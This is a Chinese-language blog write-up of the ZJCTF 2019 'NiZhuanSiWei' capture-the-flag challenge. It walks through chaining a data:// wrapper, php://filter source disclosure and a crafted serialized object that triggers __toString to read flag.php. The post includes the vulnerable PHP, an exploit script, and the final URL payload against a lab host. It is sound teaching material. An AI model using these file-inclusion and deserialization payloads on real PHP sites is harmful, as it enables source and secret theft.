---
title: "[ZJCTF 2019] NiZhuanSiWei：data:// 过第一关，php://filter 读源码 + 反序列化 __toString"
date: 2026-12-10 14:31:38 +0800
categories: [CTF竞赛]
tags: [PHP伪协议, data://, php://filter, 反序列化, __toString, ZJCTF]
---

PHP 伪协议 + 反序列化串在一起的经典题，三个参数三道关。第一关要 file_get_contents($text) === welcome to the zjctf，用 data://text/plain,welcome to the zjctf 直接满足；第二关 file 参数不能含 flag，但 include($file) 可包含任意文件——想构造反序列化 POC 得先看 useless.php 的类定义，于是用 php://filter/convert.base64-encode/resource=useless.php 读出 base64 源码（不编码会被当 PHP 执行），解出 Flag 类有个 __tostring 会 file_get_contents($this->file)。第三关 password 传序列化对象，令 file=flag.php，让 echo $password 触发 __tostring 把 flag 读出来。文中给出 useless.php 的完整 base64 与解码后的类源码、本地生成序列化 POC 的 exp、urlencode 后的对象串，以及最终三参数拼好的 payload 和回显截图。把 data://、php://filter、反序列化触发魔术方法三个点串在一条链上，是 PHP 伪协议入门很标准的一道题。
```
 <?php
$text = $_GET["text"];
$file = $_GET["file"];
$password = $_GET["password"];
if(isset($text)&&(file_get_contents($text,'r')==="welcome to the zjctf")){
    echo "<br><h1>".file_get_contents($text,'r')."</h1></br>";
    if(preg_match("/flag/",$file)){
        echo "Not now!";
        exit();
    }else{
        include($file);  //useless.php
        $password = unserialize($password);
        echo $password;
    }
}
else{
    highlight_file(__FILE__);
}
?>
```
绕过第一个
输入
```
http://node4.anna.nssnode.cn:29047/?text=data://text/plain,welcome to the zjctf
```
![image-20261210140407-ehfdzvr](https://toxic1-sudo.github.io/assets/posts/zjctf2019-nizhuansiwei/image-20261210140407-ehfdzvr.png)
根据反序列化代码我们可以推测题目想让我们构造反序列化POC触发useless.php里面的类，要想构造POC我们得知道这个类长什么样，于是问题的矛盾指向了useless.php的源码，这里只能通过`php://filter/convert.base64-encode/resource=useless.php`来查看加密后的源码（不加密会被当成php执行）
![image-20261210140525-ren9ilh](https://toxic1-sudo.github.io/assets/posts/zjctf2019-nizhuansiwei/image-20261210140525-ren9ilh.png)
```
PD9waHAgIAoKY2xhc3MgRmxhZ3sgIC8vZmxhZy5waHAgIAogICAgcHVibGljICRmaWxlOyAgCiAgICBwdWJsaWMgZnVuY3Rpb24gX190b3N0cmluZygpeyAgCiAgICAgICAgaWYoaXNzZXQoJHRoaXMtPmZpbGUpKXsgIAogICAgICAgICAgICBlY2hvIGZpbGVfZ2V0X2NvbnRlbnRzKCR0aGlzLT5maWxlKTsgCiAgICAgICAgICAgIGVjaG8gIjxicj4iOwogICAgICAgIHJldHVybiAoIlUgUiBTTyBDTE9TRSAhLy8vQ09NRSBPTiBQTFoiKTsKICAgICAgICB9ICAKICAgIH0gIAp9ICAKPz4gIAo=
```
```
<?php

class Flag{  //flag.php
    public $file;
    public function __tostring(){
        if(isset($this->file)){
            echo file_get_contents($this->file);
            echo "<br>";
        return ("U R SO CLOSE !///COME ON PLZ");
        }
    }
}
?>
```
exp
```
<?php

class Flag{  //flag.php
    public $file;
    public function __construct(){
        $this->file = "flag.php";
    }
}

$a = new Flag();
$b = serialize($a);
echo urlencode($b);
?>
```
```
O%3A4%3A%22Flag%22%3A1%3A%7Bs%3A4%3A%22file%22%3Bs%3A8%3A%22flag.php%22%3B%7D
```
最后的payload
```
text=data://text/plain,welcome to the zjctf&file=useless.php&password=O%3A4%3A%22Flag%22%3A1%3A%7Bs%3A4%3A%22file%22%3Bs%3A8%3A%22flag.php%22%3B%7D
```
![image-20261210141348-2z9jwki](https://toxic1-sudo.github.io/assets/posts/zjctf2019-nizhuansiwei/image-20261210141348-2z9jwki.png)
